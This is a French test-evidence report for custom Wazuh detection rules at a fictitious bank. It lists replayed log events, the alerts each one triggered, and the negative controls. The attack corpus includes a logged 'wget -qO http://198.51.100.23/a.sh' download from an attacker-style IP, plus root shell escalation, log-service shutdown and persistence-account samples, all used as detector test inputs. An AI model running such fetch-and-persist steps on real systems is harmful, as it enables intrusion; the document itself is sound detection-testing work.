# Preuves de test des règles - CamTrust Bank

FOWA NJAMI MICHELLE ROSEE. Date : 24/12/2026.

Méthode : chaque événement du corpus est envoyé à `/var/ossec/bin/wazuh-logtest`
(Wazuh 4.12.0, VM `10.0.137.233`) par `configs/tests/mesure_fp.py`. Le résultat est
enregistré ligne par ligne en CSV (règle déclenchée, niveau, description, événement).
Les sorties brutes de `wazuh-logtest` sont archivées dans `configs/preuves/` :
`logtest-corpus-benin.txt`, `logtest-corpus-attaque.txt`, et un extrait `cas-*.txt` par
règle déclenchée.

## 1. Synthèse

| Cas d'usage | Règle | Attendu | Obtenu sur le corpus d'attaque | Fichier de preuve |
|---|---|---|---|---|
| C12-01 | 100101 | Alerte niveau 8 | 1 alerte sur 1 événement root | `configs/preuves/cas-C12-01-100101-ssh-root.txt` |
| C12-02 | 100102 | Alerte niveau 9 | 1 alerte | `configs/preuves/cas-C12-02-100102-sudo-shell.txt` |
| C12-03 | 100103 | Alerte niveau 10 | 1 alerte | `configs/preuves/cas-C12-03-100103-usermod-sudo.txt` |
| C12-04 | 100104 | Alerte niveau 12 | 1 alerte | `configs/preuves/cas-C12-04-100104-arret-journalisation.txt` |
| C12-05 | 100105 | Alerte niveau 8 | 1 alerte | `configs/preuves/cas-C12-05-100105-beneficiaire-api.txt` |
| C12-06 | 100106 | Alerte niveau 12 | 1 alerte | `configs/preuves/cas-C12-06-100106-virement-hors-plafond.txt` |
| C12-10 (échecs) | 100109 | Alerte niveau 8 | 1 alerte | `configs/preuves/cas-C12-10-100109-echecs-vpn.txt` |
| C12-10 (succès) | 100110 | Alerte niveau 12 | 1 alerte | `configs/preuves/cas-C12-10-100110-vpn-apres-echecs.txt` |
| C12-07 (SIG-01) | 100201 | Alerte niveau 10 | 1 alerte | `configs/preuves/cas-C12-07-100201-sig01-force-brute.txt` |
| C12-08 (SIG-02) | 100202 | Alerte niveau 10 | 1 alerte | `configs/preuves/cas-C12-08-100202-sig02-compte-local.txt` |
| C12-09 (SIG-03) | 100203 | Alerte niveau 8 | 1 alerte | `configs/preuves/cas-C12-09-100203-sig03-wget-curl.txt` |

Total : 11 alertes du catalogue sur le corpus d'attaque (25 événements), qui couvrent les
10 cas d'usage (C12-10 compte deux règles). Aucun contrôle négatif du corpus d'attaque ne
déclenche de règle du catalogue (connexion SSH de `jkouam`, sudo `apt update`).

## 2. Preuves détaillées

### C12-01 - 100101 (SSH root)

```
Dec 24 02:10:01 ubuntu-server sshd[4401]: Accepted password for root from 198.51.100.23 port 51234 ssh2
-> id: '100101'  level: '8'  CamTrust - Connexion SSH reussie du compte root depuis 198.51.100.23.
```

### C12-02 - 100102 (sudo vers shell)

```
Dec 24 02:12:00 ubuntu-server sudo: jkouam : TTY=pts/1 ; PWD=/home/jkouam ; USER=root ; COMMAND=/bin/bash -i
-> id: '100102'  level: '9'  CamTrust - Elevation sudo vers un shell par jkouam.
```

### C12-03 - 100103 (usermod sudo)

```
Dec 24 02:13:00 ubuntu-server usermod[4500]: add 'jkouam' to group 'sudo'
-> id: '100103'  level: '10'  CamTrust - Ajout du compte jkouam au groupe sudo.
```

### C12-04 - 100104 (arrêt de la journalisation)

```
Dec 24 02:14:00 ubuntu-server systemd[1]: Stopping rsyslog.service - System Logging Service...
-> id: '100104'  level: '12'  CamTrust - Arret du service de journalisation systeme.
```

### C12-05 - 100105 (bénéficiaire CBS par API)

```
2026-12-24T02:15:10Z cbs-app01 MODIF_BENEFICIAIRE ref=MB990001 user=jkouam src=198.51.100.23 compte=CM21-0042 montant=0 canal=api beneficiaire=CM21-7781 hors_plafond=false validation=aucune
-> id: '100105'  level: '8'  CamTrust - Modification du beneficiaire du compte CM21-0042 via l'API par jkouam.
```

### C12-06 - 100106 (virement hors plafond)

```
2026-12-24T02:16:20Z cbs-app01 VIREMENT ref=TX990002 user=jkouam src=198.51.100.23 compte=CM21-0042 montant=8500000 canal=web beneficiaire=CM21-7781 hors_plafond=true validation=aucune
-> id: '100106'  level: '12'  CamTrust - Virement hors plafond de 8500000 FCFA du compte CM21-0042 sans validation superviseur.
```

### C12-10 - 100109 puis 100110 (VPN)

```
2026-12-24T02:20:19Z vpn-gw01 AUTH_FAIL user=mkouam src=198.51.100.23 method=password reason=bad_password
-> id: '100109'  level: '8'  CamTrust - Echecs d'authentification VPN repetes depuis 198.51.100.23.
2026-12-24T02:20:40Z vpn-gw01 AUTH_OK user=mkouam src=198.51.100.23 method=otp session=9c41d2
-> id: '100110'  level: '12'  CamTrust - Authentification VPN reussie pour mkouam apres plusieurs echecs depuis 198.51.100.23 : compte probablement compromis.
```

### C12-07 - 100201 (force brute SSH, SIG-01)

```
Dec 24 02:30:18 ubuntu-server sshd[4608]: Failed password for operateur from 203.0.113.9 port 42008 ssh2
-> id: '100201'  level: '10'  CamTrust (Sigma SIG-01) - Force brute SSH depuis 203.0.113.9.
```

### C12-08 - 100202 (création de compte local, SIG-02)

```
Dec 24 02:35:00 ubuntu-server useradd[4700]: new user: name=maintenance, UID=1002, GID=1002, home=/home/maintenance, shell=/bin/bash, from=none
-> id: '100202'  level: '10'  CamTrust (Sigma SIG-02) - Creation du compte local maintenance.
```

### C12-09 - 100203 (wget/curl, SIG-03)

```
type=EXECVE msg=audit(1766549720.552:5120): argc=3 a0="wget" a1="-qO" a2="http://198.51.100.23/a.sh"
-> id: '100203'  level: '8'  CamTrust (Sigma SIG-03) - Telechargement d'un outil via wget ou curl.
```

## 3. Contrôles négatifs et exceptions

| Contrôle | Résultat attendu | Résultat obtenu |
|---|---|---|
| SSH de `jkouam` (utilisateur normal) | pas de 100101 | règle 5715 seulement |
| sudo `apt update` | pas de 100102 | règle 5402 seulement |
| 6 échecs VPN du helpdesk 10.0.137.77 | pas de 100109 | 100107 seul, pas de 100109 |
| 8 échecs SSH de la sonde 10.0.137.50 | pas de 100201 | règle 5763 seule |
| useradd UID 998 et 999 | pas de 100202 | règle 5902 seule |
| wget/curl du miroir interne | pas de 100203 | exception 100299, niveau 0 |
| sudo du script svc-backup | pas de 100102 | exception 100199, niveau 0 |

## 4. Alertes réelles du manager

Les journaux ont aussi été déposés dans les fichiers collectés par le manager
(`/var/log/auth.log`, `/var/log/syslog`, `/var/log/camtrust/vpn.log`,
`/var/log/camtrust/cbs.log`, `/var/log/audit/audit.log`). Le manager a écrit 38 alertes
CamTrust dans `/var/ossec/logs/alerts/alerts.json`, dont 13 alertes du catalogue
(certaines règles ont été déclenchées deux fois lors des rejeux). Export :
`configs/preuves/alertes-manager-camtrust.json` et `.csv`.
